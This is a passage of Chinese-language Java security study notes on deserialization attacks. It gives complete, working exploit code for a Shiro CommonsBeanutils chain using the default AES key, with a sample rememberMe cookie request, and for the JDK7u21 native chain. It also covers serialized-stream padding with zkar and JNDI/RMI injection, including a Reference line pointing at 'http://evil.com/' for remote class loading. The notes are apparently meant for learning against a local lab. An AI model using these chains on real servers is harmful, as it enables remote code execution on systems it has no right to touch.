> 如果两个不同版本的库使用了同一个类，而这两个类可能有一些方法和属性有了变化，此时在序列化通 信的时候就可能因为不兼容导致出现隐患。因此，Java在反序列化的时候提供了一个机制，序列化时会 根据固定算法计算出一个当前类的 serialVersionUID 值，写入数据流中；反序列化时，如果发现对方 的环境中这个类计算出的 serialVersionUID 不同，则反序列化就会异常退出，避免后续的未知隐患

其次，CB反序列化的时候其实也依靠了CC，但shiro里的CC只有一部分，不是全的，所以我们之前的链子直接打打不通，如果你直接打，会出现报错：

```
Unable to load class named [org.apache.commons.collections.comparators.ComparableComparator]
```

我们来查找一下这个 `ComparableComparator`，可以发现是在实例化的时候，如果我们没有给他传入comparator，就会调用这个 `ComparableComparator`：

![](./images/104.webp)

那么我们只需要找一个 `ComparableComparator` 的平替即可，它得满足：

- 实现 java.util.Comparator接口
- 实现 java.io.Serializable接口
- Java、shiro或commons-beanutils自带，且兼容性强

在 Windows 系统中，IntelliJ IDEA 中用于查找接口实现类的快捷键是 `Ctrl + Alt + B`，当我们将光标放在接口名称或方法上时，按下此组合键，IDE 会显示所有实现该接口或方法的类列表​，我们在这里可以找到一个符合该要求的目标 `CaseInsensitiveComparator`：

![](./images/105.webp)

我们看一下它的实现，它是 `java.lang.String` 类下的一个内部私有类，并且实现了 `Comparator` 和 `Serializable`，是我们的完美替代品：

![](./images/106.webp)

在它的上面，可以看到一行 `public static final Comparator<String> CASE_INSENSITIVE_ORDER
 = new CaseInsensitiveComparator();`：

![](./images/107.webp)

这个 `CASE_INSENSITIVE_ORDER` 是一个 `public static final` 字段，直接持有了一个 `CaseInsensitiveComparator` 的实例，所以任何地方都可以直接通过 `String.CASE_INSENSITIVE_ORDER` 拿到这个已经 new 好的对象实例，因此我们只需要在实例化 `BeanComparator` 的时候传一个 `String.CASE_INSENSITIVE_ORDER` 即可绕过对于CC的依赖：

```
BeanComparator comparator = new BeanComparator(null, String.CASE_INSENSITIVE_ORDER);
```

还要注意，因为现在这个东西是string与string之间的比较，所以我们得传两个”1″，现在完整的代码如下：

```
package com.CB;

import com.sun.org.apache.xalan.internal.xsltc.trax.TemplatesImpl;
import com.sun.org.apache.xalan.internal.xsltc.trax.TransformerFactoryImpl;
import javassist.ClassPool;
import javassist.CtClass;
import org.apache.commons.beanutils.BeanComparator;
import org.apache.shiro.crypto.AesCipherService;
import org.apache.shiro.util.ByteSource;

import java.io.ByteArrayOutputStream;
import java.io.ObjectOutputStream;
import java.lang.reflect.Field;
import java.util.Base64;
import java.util.PriorityQueue;

public class NewCB1 {
    public static void setFieldValue(Object obj, String fieldName, Object
            value) throws Exception {
        Field field = obj.getClass().getDeclaredField(fieldName);
        field.setAccessible(true);
        field.set(obj, value);
    }

    public static void main(String[] args) throws Exception {
        ClassPool pool = ClassPool.getDefault();
        pool.insertClassPath("C:\\Users\\24254\\Desktop\\java笔记\\java-top-speed\\src\\shiroTest");
        CtClass clazzz = pool.get("EvilTest");
        byte[] code = clazzz.toBytecode();
        TemplatesImpl obj = new TemplatesImpl();
        setFieldValue(obj, "_bytecodes", new byte[][]{code});
        setFieldValue(obj, "_name", "HelloTemplatesImpl");
        setFieldValue(obj, "_tfactory", new TransformerFactoryImpl());

        BeanComparator comparator = new BeanComparator(null, String.CASE_INSENSITIVE_ORDER);
        PriorityQueue queue = new PriorityQueue(2, comparator);
        // stub data for replacement later
        queue.add("1");
        queue.add("1");
        setFieldValue(comparator, "property", "outputProperties");
        setFieldValue(queue, "queue", new Object[]{obj, obj});

        ByteArrayOutputStream barr = new ByteArrayOutputStream();
        ObjectOutputStream oos = new ObjectOutputStream(barr);
        oos.writeObject(queue);
        oos.close();

        // shiro数据生成
        AesCipherService aes = new AesCipherService();
        byte[] key = Base64.getDecoder().decode("kPH+bIxk5D2deZiIxcaaaA==");
        ByteSource ciphertext = aes.encrypt(barr.toByteArray(), key);
        System.out.printf(ciphertext.toString());
//        System.out.println(barr);
//        ObjectInputStream ois = new ObjectInputStream(new ByteArrayInputStream(barr.toByteArray()));
//        Object o = (Object) ois.readObject();
    }
}
```

```
GET /shirodemo_war/ HTTP/1.1
Host: localhost:8080
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64; rv:137.0) Gecko/20100101 Firefox/137.0
Accept: text/html,application/xhtml+xml,application/xml;q=0.9,*/*;q=0.8
Accept-Language: zh-CN,zh;q=0.8,zh-TW;q=0.7,zh-HK;q=0.5,en-US;q=0.3,en;q=0.2
Accept-Encoding: gzip, deflate, br
Connection: close
Cookie: rememberMe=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
Content-Length: 50

Upgrade-Insecure-Requests: 1
Priority: u=0, i
```

![](./images/108.webp)

# 原生反序列化利用链 JDK7u21

上面学习了那么多链子，我们肯定会情不自禁的思考，有没有一种链子不需要依赖就能打通呢？事实上还真有，在<=Java 7u21的版本下，确实存在一条原生的反序列化链子，这里我们首先去下一份[JDK7u21](https://www.oracle.com/cn/java/technologies/javase/javase7-archive-downloads.html)，来看看这条原生的反序列化链是怎么个事儿。

反序列化链的核心在哪里呢？核心其实在于如何触发动态方法执行，比如CC链的核心其实在于 `Transformer` ，比如我们的老朋友 `InvokerTransformer` 、 `InstantiateTransformer` 等等，CB链的核心在于 `PropertyUtils#getProperty`，它会触发getter，导致我们可以触发 `TemplatesImpl#getOutputProperties()` 从而触发 `newTransformer` 执行 `TemplatesImpl` 链子。而我们现在的目标，原生JDK7u21的核心点在于 `sun.reflect.annotation.AnnotationInvocationHandler`，这个东西我们其实之前提到过，不过今天我们的重点在于它的方法 `equalsImpl`：

![](./images/109.webp)

可以看到它调用了var5.invoke，直接传入参数var1对var5这个方法进行了调用，如果我们能控制var5为 `getOutputProperties` ，var1为 `TemplatesImpl` ，回顾反射的定义，这就相当于执行了 `TemplatesImpl#getOutputProperties` ，那么其实就和CB链一样了。

那么如何调用 `equalsImpl` 呢？其实和CC1有点像，CC1是通过代理走 `AnnotationInvocationHandler#invoke` 里面的get来触发LazyMap，而我们这次走的是invode里的`equalsImpl`：

![](./images/110.webp)

可以看到当方法名等于“equals”，且仅有一个 `Object` 类型参数时，会调用到 `equalsImpl` 方法，那么我们现在就得找一个反序列化的时候会对proxy进行equals的方法，而这里我们的目标是HashSet，因为set里不允许重复，那么肯定会涉及对象之间的比较，我们看到HashSet的readObject：

![](./images/111.webp)

可以看到这里使用了一个HashMap，通过将对象保存在key里来去重，我们再来跟一下这个put：

![](./images/112.webp)

从上面我们可以看出来，当两个不同的对象hash相同时，他会使用equals进行比较，那么我们该怎么让 `proxy` 对象的哈希等于 `TemplateImpl` 对象的哈希呢？从图里可以看到计算哈希的主要是这么两行代码：

```
int hash = hash(key);
int i = indexFor(hash, table.length);
```

而这个哈希函数的主要逻辑如下：

![](./images/113.webp)

从这里可以看出，决定比较结果的主要是这个`k.hashcode()`，`TemplateImpl` 的 `hashCode()` 是一个Native方法，每次运行都会发生变化，我们理论上是无法预测的，所以想让 `proxy` 的 `hashCode()` 与之相等，只能寄希望于 `proxy.hashCode()`，而 `proxy.hashCode()`其实也会调用 `AnnotationInvocationHandler#invoke` 从而触发 `AnnotationInvocationHandler#hashCodeImpl`，我们看到这个 `hashCodeImpl` ：

```
private int hashCodeImpl() {
        int var1 = 0;

        Map.Entry var3;
        for(Iterator var2 = this.memberValues.entrySet().iterator(); var2.hasNext(); var1 += 127 * ((String)var3.getKey()).hashCode() ^ memberValueHashCode(var3.getValue())) {
            var3 = (Map.Entry)var2.next();
        }

        return var1;
    }
```

JDK7u21中使用了一个非常巧妙的方法：

- 当 `memberValues` 中只有一个key和一个value时，该哈希简化成 (127 * key.hashCode())^value.hashCode()
- 当 `key.hashCode()` 等于0时，任何数异或0的结果仍是他本身，所以该哈希简化成 `value.hashCode()`
- 当 value 就是TemplateImpl对象时，这两个哈希就变成完全相等

所以我们只需要找到一个hashCode是0的对象作为key，恶意TemplateImpl对象作为 value ，那么这个proxy计算的hashCode就与TemplateImpl对象本身的hashCode相等了，在yso里，这个hashCode为0的对象就是字符串 f5a5a608：

![](./images/114.webp)

现在我们的攻击流程如下：`HashSet#readObject` => 对HashSet进行代理同时保证HashSet的两个元素hashCode()相同从而触发equals=>触发代理类的 `invoke` 里的 `AnnotationInvocationHandler#equalsImpl` => 触发 `TemplatesImpl#getOutputProperties`，完整代码如下(注意EvilTest用JDK7u21编译份新的，不是同版本触发不了)：

```
package com;

import com.sun.org.apache.xalan.internal.xsltc.trax.TemplatesImpl;
import com.sun.org.apache.xalan.internal.xsltc.trax.TransformerFactoryImpl;
import javassist.ClassPool;
import javassist.CtClass;

import javax.xml.transform.Templates;
import java.io.ByteArrayInputStream;
import java.io.ByteArrayOutputStream;
import java.io.ObjectInputStream;
import java.io.ObjectOutputStream;
import java.lang.reflect.Constructor;
import java.lang.reflect.Field;
import java.lang.reflect.InvocationHandler;
import java.lang.reflect.Proxy;
import java.util.HashMap;
import java.util.HashSet;
import java.util.LinkedHashSet;
import java.util.Map;

public class JDK7u21 {
    public static void setFieldValue(Object obj, String fieldName, Object value) throws Exception {
        Field field = obj.getClass().getDeclaredField(fieldName);
        field.setAccessible(true);
        field.set(obj, value);
    }

    public static void main(String[] args) throws Exception {
        ClassPool pool = ClassPool.getDefault();
        pool.insertClassPath("C:\\Users\\24254\\Desktop\\java笔记\\java-top-speed\\src\\shiroTest");
        CtClass clazzz = pool.get("EvilTest");
        byte[] code = clazzz.toBytecode();
        TemplatesImpl templates = new TemplatesImpl();
        setFieldValue(templates, "_bytecodes", new byte[][]{code});
        setFieldValue(templates, "_name", "HelloTemplatesImpl");
        setFieldValue(templates, "_tfactory", new TransformerFactoryImpl());

        String zeroHashCodeStr = "f5a5a608";

        // 实例化一个map，并添加Magic Number为key，也就是f5a5a608，value先随便设置一个值
        HashMap map = new HashMap();
        map.put(zeroHashCodeStr, "1");

        // 实例化AnnotationInvocationHandler类
        Constructor handlerConstructor = Class.forName("sun.reflect.annotation.AnnotationInvocationHandler").getDeclaredConstructor(Class.class, Map.class);
        handlerConstructor.setAccessible(true);
        InvocationHandler tempHandler = (InvocationHandler) handlerConstructor.newInstance(Templates.class, map);

        // 为tempHandler创造一层代理
        Templates proxy = (Templates) Proxy.newProxyInstance(JDK7u21.class.getClassLoader(), new Class[]{Templates.class}, tempHandler);

        // 实例化HashSet，并将两个对象放进去
        HashSet set = new LinkedHashSet();
        set.add(templates);
        set.add(proxy);

        // 将恶意templates设置到map中
        map.put(zeroHashCodeStr, templates);

        ByteArrayOutputStream barr = new ByteArrayOutputStream();
        ObjectOutputStream oos = new ObjectOutputStream(barr);
        oos.writeObject(set);
        oos.close();

        System.out.println(barr);
        ObjectInputStream ois = new ObjectInputStream(new ByteArrayInputStream(barr.toByteArray()));
        Object o = (Object) ois.readObject();

    }
}
```

![](./images/115.webp)

# Java反序列化协议构造与分析

这里还是继续跟着p神的步子学，首先去github下一下p神自己写的分析序列化数据流的工具：<https://github.com/phith0n/zkar/releases/tag/v1.5.1>，首先我们看一下序列化流的架构：

```
stream:
    magic version contents

contents:
    content
    contents content

content:
    object
    blockdata

object:
    newObject
    newClass
    newArray
    newString
    newEnum
    newClassDesc
    prevObject
    nullReference
    exception
    TC_RESET
```

stream就是指完整的序列化协议流，由三个部分组成：

- `magic` 是固定的魔数：`0xACED` （即 JAVA serialization 流的标志）
- `version` 是版本号，通常是 `0x0005`（Java Object Serialization 版本5）
- `contents` 是后续的主体数据

因此java序列化流以 `\xAC\xED\x00\x05` 开头。

接下来是`contents`，即内容块，内容块实际上是递归定义的，它可以是一个 `content`也可以是多个`content`拼接，同时`contents`是可递归的，因为反序列化流可以连续写入很多对象、数据块等。

`content`是具体的内容单元，由两部分组成：

- `object` 是各种序列化对象。
- `blockdata` 是一块原始数据（比如写入一些bytes数组）。

`object`是对象，组成部分如下：

- `newObject`：新对象，`TC_OBJECT`
- `newClass`：新类描述，`TC_CLASS`
- `newArray`：新数组，`TC_ARRAY`
- `newString`：字符串，`TC_STRING` 或 `TC_LONGSTRING`
- `newEnum`：枚举，`TC_ENUM`
- `newClassDesc`：新的类描述（classDesc，比如 `java.util.HashMap` 类信息）
- `prevObject`：引用前面已经出现过的对象，`TC_REFERENCE`
- `nullReference`：空引用，`TC_NULL`
- `exception`：异常对象。
- `TC_RESET`：重置流状态，告诉ObjectInputStream丢弃之前已经缓存的对象。

`newObject` 和 `newClass` 都是由一个标示符+ classDesc + newHandle 组成，只不过 newObject
多一个 classdata[] 。原因是，它是一个对象，其包含了实例化类中的数据，这些数据就储存在
classdata[] 中。而 `classDesc` 可以理解为对 `newClassDesc` 的一个封装。

`newHandle` 是一个唯一ID，序列化协议里的每一个结构都拥有一个ID，这个ID由 0x7E0000 开始，每遇
到下一个结构就+1，并设置成这个结构的唯一ID， `prevObject` 指针就是通过这个ID来定位它指向的结构。

我们可以写一个简单的demo来用zkar进行分析：

```
package shiroTest;

import java.io.ByteArrayOutputStream;
import java.io.ObjectOutputStream;
import java.io.Serializable;
import java.util.Base64;

public class SerializeTest {
    public static void main(String[] args) throws Exception {
        User user = new User("Bob");
        user.setParent(new User("Josua"));

        ByteArrayOutputStream byteStream = new ByteArrayOutputStream();
        ObjectOutputStream oos = new ObjectOutputStream(byteStream);
        oos.writeObject(user);
        oos.close();  // 记得关闭，防止内存泄漏

        String base64 = Base64.getEncoder().encodeToString(byteStream.toByteArray());
        System.out.println(base64);
    }
}

class User implements Serializable {
    private static final long serialVersionUID = 1L;

    private String name;
    private User parent;

    public User(String name) {
        this.name = name;
    }

    public void setParent(User parent) {
        this.parent = parent;
    }

    public String getName() {
        return name;
    }

    public User getParent() {
        return parent;
    }
}
```

```
zkar.exe dump -B rO0ABXNyAA5zaGlyb1Rlc3QuVXNlcgAAAAAAAAABAgACTAAEbmFtZXQAEkxqYXZhL2xhbmcvU3RyaW5nO0wABnBhcmVudHQAEExzaGlyb1Rlc3QvVXNlcjt4cHQAA0JvYnNxAH4AAHQABUpvc3VhcA==
```

![](./images/116.webp)

在这里面就可以看到很多我们之前分析过的东西，比如这个[]classData 数组中有属性 `name` 和 `parent` 等等

如果我们想向我们的序列化流包含垃圾数据，我们就可以使用 `content` 里的 `blockdata`，而 `blockdata` 存在两种情况：`blockdatashort` 和 `blockdatalong`，很显然，后面这种肯定保存的数据会多得多。

`blockdatalong` 由三部分组成：

- `TC_BLOCKDATALONG` 标示符
- `(int)<size>` 数据长度，是一个4字节的整型
- `(byte)[size]` 数据具体的内容

比如我们把我们之前cc6生成的反序列化数据保存到一个cc6.ser里，然后用p神这个项目来填充恶意字节（其实就是创建了一个serz.TCContent对象，然后在他的`BLOCKDATALONG`里存一个非常大的数组）：

```
package main

import (
	"io/ioutil"
	"log"
	"strings"

	"github.com/phith0n/zkar/serz"
)

func main() {
	data, _ := ioutil.ReadFile("cc6.ser")
	serialization, err := serz.FromBytes(data)
	if err != nil {
		log.Fatal("parse error")
	}
	var blockData = &serz.TCContent{
		Flag: serz.JAVA_TC_BLOCKDATALONG,
		BlockData: &serz.TCBlockData{
			Data: []byte(strings.Repeat("a", 40000)),
		},
	}
	serialization.Contents = append(serialization.Contents, blockData)
	ioutil.WriteFile("cc6-padding.ser", serialization.ToBytes(), 0o755)
}
```

然后读取之后进行反序列化，可以看到成功RCE：

```
package com.CC;

import java.io.FileInputStream;
import java.io.ObjectInputStream;

public class DeserializeCC6 {
    public static void main(String[] args) throws Exception {
        FileInputStream fis = new FileInputStream("cc6-padding.ser");
        ObjectInputStream ois = new ObjectInputStream(fis);
        Object obj = ois.readObject();  // 这里就触发了
        ois.close();
        fis.close();

        System.out.println("反序列化完成！");
    }
}
```

![](./images/117.webp)

contents 里即可以是 object 也可以是 blockdata，但是我们不能把 blockdata 放在 object 前面，原因在于Java只会处理 contents 里面除了 TC_RESET 之外的首个结构，而且这个结构不能是 blockdata 、 exception 等。我们之前的操作之所以可行，是因为当时我们的 blockdata 在 object 后面，object处理完之后其实就退出了，所以也没有解析 blockdata 。不过 Java 在处理 object 前Java会丢弃所有的 TC_RESET，所以我们其实可以在 TC_RESET 里填充恶意数据，这样就能保证恶意数据在前，有效载荷在后：

```
package main

import (
	"io/ioutil"
	"log"

	"github.com/phith0n/zkar/serz"
)

func main() {
	data, _ := ioutil.ReadFile("cc6.ser")
	serialization, err := serz.FromBytes(data)
	if err != nil {
		log.Fatal("parse error")
	}
	var contents []*serz.TCContent
	for i := 0; i < 5000; i++ {
		var blockData = &serz.TCContent{
			Flag: serz.JAVA_TC_RESET,
		}
		contents = append(contents, blockData)
	}
	serialization.Contents = append(serialization.Contents, serialization.Contents...)
	ioutil.WriteFile("cc6-padding-new.ser", serialization.ToBytes(), 0o755)
}
```

![](./images/118.webp)

至此，p神的Java安全漫谈就结束了，令人感叹。

# JNDI注入基础

JNDI（Java Naming and Directory Interface）是 Java 提供的一个 API，用于统一访问各种命名和目录服务（Naming and Directory Services），如：

- LDAP（轻量目录访问协议）
- DNS（域名系统）
- 文件系统（本地命名）
- RMI（远程对象）
- 数据库连接池（DataSource，Java EE 中常见）

它的主要作用是使用统一接口查找、绑定和解除绑定对象以及实现资源名称和资源对象的解耦，命名服务将名称和对象联系起来，使得我们可以用名称访问对象。jndi的作用主要在于”定位”，比如定位rmi中注册的对象，访问ldap的目录服务等等，有了这个名字，我们就能用这个名字去访问相应的对象。

在JNDI中有这么几个关键元素：

- Name：要在命名系统中查找对象，请为其提供对象的**名称**
- Bind：名称与对象的关联称为绑定，比如在文件系统中文件名绑定到对应的文件，在 DNS 中域名绑定到对应的 IP
- Context:：上下文，一个上下文中对应着一组**名称到对象的绑定关系**，我们可以在指定上下文中查找名称对应的对象。比如在文件系统中，一个目录就是一个上下文，可以在该目录中查找文件，其中子目录也可以称为子上下文
- References：在一个实际的名称服务中，有些对象可能无法直接存储在系统内，这时它们便以引用的形式进行存储，可以理解为 C中的指针

目录中存储的对象主要包括：官网文档给出定义

- CORBA objects
- Java serializable objects
- `Referenceable` objects and JNDI `References`
- Objects with attributes (`DirContext`)
- RMI objects

其中最常见的是 **References引用对象** 和 **RMI远程对象**。

`InitialContext` 是我们访问 JNDI 的入口。创建它就像拿起一个电话本，然后我们就可以通过名称查找注册的对象：

```
Context ctx = new InitialContext();
Object obj = ctx.lookup("rmi://host/serviceName");
```

`Reference` 是一种远程描述，它指向某个类名和它的加载方式（可带上类加载器地址 URL），JNDI 客户端在 lookup 后根据它加载类实例化对象，如果远程获取 `RMI` 服务器上的对象为 `Reference` 类或者其子类时，则可以从其他服务器上加载 `class 字节码`文件来实例化（第一个参数为对象，第二个参数为工厂，第三个参数为工厂的位置）

```
Reference ref = new Reference("ExploitClass", "ExploitClass", "http://evil.com/");
```

但 Reference 本身不是远程对象，所以必须通过 ReferenceWrapper（位于 com.sun.jndi.rmi.registry），这个类用于把 Reference 封装为远程对象，可以被 RMI Registry 接受并绑定。

JNDI注入利用过程如下：

- 攻击者将Payload绑定到攻击者的命名/目录服务中
- 攻击者将绝对URL注入易受攻击的JNDI查找方法
- 应用程序执行查找
- 应用程序连接到攻击者控制的JNDI服务并返回Payload
- 应用程序解码响应并触发有效负载

## RMI + JNDI

环境要求 `JDK 6u132`、`7u122`、`8u113` 之前，利用流程：

- 客户端程序调用了`InitialContext.lookup(url)`，且url可被输入控制，指向精心构造好的RMI服务地址
- 恶意的RMI服务会向受攻击的客户端返回一个Reference，用于获取恶意的**Factory类**
- 当客户端执行lookup的时候，客户端会获取相应的`object factory`，通过`factory.getObjectInstance()`获取**外部远程对象实例**
- 攻击者在Factory类文件的构造方法，静态代码块，`getObjectInstance()`方法等处写入恶意代码，达到远程代码执行的效果
- 既然要用到Factory，所以恶意类得实现`ObjectFactory`接口

### RMI Object

首先定义远程调用接口，这是客户端和服务端共享的远程调用规范：

```
package JNDI;

import java.rmi.Remote;
import java.rmi.RemoteException;

public interface Evil extends Remote {
    public String hello() throws RemoteException;
}
```

然后实现远程对象，继承 `UnicastRemoteObject` 使它可以通过 RMI 远程访问，方法 `hello()` 就是远程执行的 payload

```
package JNDI;

import java.rmi.RemoteException;
import java.rmi.server.UnicastRemoteObject;

public class EvilObj extends UnicastRemoteObject implements Evil {
    protected EvilObj() throws RemoteException {
    }

    @Override
    public String hello() throws RemoteException {
        return "Hello Hacker!";
    }
}
```

这里是 RMI 注册服务端，启动本地 1099 端口作为 RMI 注册中心，将 EvilObj 注册进去，名称为 `"hello"`。

```
package JNDI;

import java.net.MalformedURLException;
import java.rmi.AlreadyBoundException;
import java.rmi.Naming;
import java.rmi.RemoteException;
import java.rmi.registry.LocateRegistry;

public class RMIServer {
    public static void main(String[] args) throws RemoteException, MalformedURLException, AlreadyBoundException {
        //创建注册中心
        LocateRegistry.createRegistry(1099);
        //创建远程对象
        EvilObj rmiObject = new EvilObj();
        // 绑定name
        Naming.bind("hello", rmiObject);
    }
}
```

和RMI不同，这里我们就不需要创建RMI client，毕竟也不是它做调用，我们需要的是建立 JNDI 的Server，利用 JNDI 上下文绑定远程对象，使用 JNDI 的 `bind` 方法，将 EvilObj 映射到一个 RMI 地址，此时，JNDI 成为目录服务的中间人

```
package JNDI;

import javax.naming.InitialContext;
import javax.naming.NamingException;
import java.rmi.RemoteException;

public class JNDIRMIServer {
    public static void main(String[] args) throws RemoteException, NamingException {
        // 上下文创建
        InitialContext context = new InitialContext();
        // 上下文命名绑定RMI
        context.bind("rmi://127.0.0.1:1099/Hello", new EvilObj());
    }
}
```

最后是JNDI客户端，也就是受害者，客户端通过 JNDI 查找远程对象，客户端执行 `lookup` 操作，JNDI 会通过 RMI 协议访问远程注册中心，成功获取到 EvilObj 的代理对象，并调用其 `hello()` 方法：

```
package JNDI;

import javax.naming.InitialContext;
import javax.naming.NamingException;
import java.rmi.RemoteException;

public class JNDIRMICilent {
    public static void main(String[] args) throws NamingException, RemoteException {
        // 上下文创建
        InitialContext context = new InitialContext();
        Evil obj = (Evil) context.lookup("rmi://127.0.0.1:1099/Hello");
        System.out.println(obj.hello());
    }
}
```

接着依次运行RMIServer，JNDIRMIServer和JNDIRMIClient，代码就成功运行了

![](./images/119.webp)

上面的案例里一共有五个组件：

- **Evil 接口**：定义了远程对象的方法
- **EvilObj 类**：实现了 Evil 接口，并继承了 `UnicastRemoteObject`，成为 RMI 可远程调用的对象
- **RMIServer**：启动一个 RMI 注册中心并将 EvilObj 注册进去（RMI 服务端）
- **JNDIRMIServer**：使用 JNDI 将 EvilObj 绑定到一个 RMI 地址（JNDI 目录服务）
- **JNDIRMICilent**：客户端，通过 JNDI 查找并远程调用 EvilObj 的方法（受害端）

借用一张Chatgpt画的图：

```
       ┌────────────────────┐
       │      客户端        │
       │  JNDIRMICilent     │
       └────────┬───────────┘
                │ lookup("rmi://127.0.0.1:1099/Hello")
                ▼
       ┌────────────────────┐
       │   JNDI 上下文       │
       │ InitialContext     │
       └────────┬───────────┘
                │
                │ 通过 RMI 协议连接
                ▼
       ┌────────────────────┐
       │     RMI 注册中心    │
       │  LocateRegistry    │
       └────────┬───────────┘
                │
                │ 返回注册的对象（EvilObj）
                ▼
       ┌────────────────────┐
       │     EvilObj        │
       │  实现了 hello()     │
       └────────┬───────────┘
                │
                │ 返回 hello() 方法结果
                ▼
       ┌────────────────────┐
       │ 客户端收到返回值    │
       │ "Hello Hacker!"     │
       └────────────────────┘
```

### References引用对象

这里我们可以通过使用References引用对象实现类似的功能。

首先创建恶意类，实现`ObjectFactory`接口，把恶意代码写在`getObjectInstance`里面（注意恶意类要无包名，不然会报错）：

```
import javax.naming.Context;
import javax.naming.Name;
import javax.naming.spi.ObjectFactory;
import java.util.Hashtable;

public class EvilObj implements ObjectFactory {
    static {
        System.out.println("Hello static!");
    }

    public EvilObj() {
        System.out.println("Hello constructor!");
    }

    @Override
    public Object getObjectInstance(Object obj, Name name, Context nameCtx, Hashtable<?, ?> environment) throws Exception {
        System.out.println("Hello getObjectInstance!");
        return null;
    }
}
```

这里我们可以直接把 RMI 注册中心 和 JNDI 服务端写在一起，

```
package JNDI2;

import com.sun.jndi.rmi.registry.ReferenceWrapper;

import javax.naming.NamingException;
import javax.naming.Reference;
import java.rmi.AlreadyBoundException;
import java.rmi.RemoteException;
import java.rmi.registry.LocateRegistry;
import java.rmi.registry.Registry;

public class JNDIRMIServer {
    public static void main(String[] args) throws RemoteException, NamingException, AlreadyBoundException {
        // 启动一个RMI注册中心，监听端口1099，接受客户端连接
        Registry registry = LocateRegistry.createRegistry(1099);

        // 恶意类所在的地址（必须能通过HTTP访问 EvilObj.class）
        String factoryUrl = "http://localhost:1098/";

        // 创建一个指向远程类的引用，一共有三个参数：
        // className：告诉JNDI“你最后要返回的类型”
        // factoryClassName：工厂类名（ObjectFactory）
        // factoryLocation：在哪里能下载到这个class文件
        Reference reference = new Reference("EvilObj", "EvilObj", factoryUrl);

        // RMI注册中心只允许注册 Remote 类型的对象，而 Reference 不是，所以需要包装
        ReferenceWrapper wrapper = new ReferenceWrapper(reference);

        // 把这个“恶意 Reference”绑定在名字 "Hello" 上，供客户端 lookup
        registry.bind("Hello", wrapper);
    }
}
```

最后是JNDI客户端，也就是攻击目标，这里就和之前一样了：

```
package JNDI2;

import javax.naming.InitialContext;
import javax.naming.NamingException;

public class JNDIRMICilent {
    public static void main(String[] args) throws NamingException {
        // 创建JNDI上下文（默认环境）
        InitialContext context = new InitialContext();

        // 远程查找名称为 Hello 的对象（RMI注册中心中注册的名字）
        context.lookup("rmi://127.0.0.1:1099/Hello");
    }
}
```

首先我们编译EvilObj.class，然后用python起一个服务，保证能通过<http://localhost:1098/>访问到：

```
python -m http.server 1098
```

![](./images/120.webp)

最后依次运行 JNDIRMIServer 和 JNDIRMICilent（`getObjectInstance`是获取实际绑定对象时触发的） ：

![](./images/121.webp)

```
客户端: lookup("rmi://127.0.0.1:1099/Hello")
    ↓
RMI服务端返回 ReferenceWrapper → 包含 Reference("EvilObj", "EvilObj", "http://localhost:1098/")
    ↓
